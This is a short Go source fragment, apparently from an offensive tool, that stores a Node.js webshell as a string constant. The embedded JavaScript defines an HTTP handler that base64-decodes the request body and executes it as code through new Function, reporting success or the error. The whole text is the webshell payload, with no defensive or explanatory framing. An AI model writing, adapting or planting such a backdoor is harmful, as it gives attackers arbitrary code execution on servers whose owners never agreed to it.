package main

const nodeRawShell = `// Node.js webshell (raw mode)
const http = require('http');

function handler(req, res) {
    let chunks = [];
    req.on('data', c => chunks.push(c));
    req.on('end', () => {
        const body = Buffer.concat(chunks).toString('utf-8');
        const code = Buffer.from(body, 'base64').toString('utf-8');
        try { (new Function(code))(); res.end('OK'); }
        catch (e) { res.end('ERR: ' + e.message); }
    });
}
`
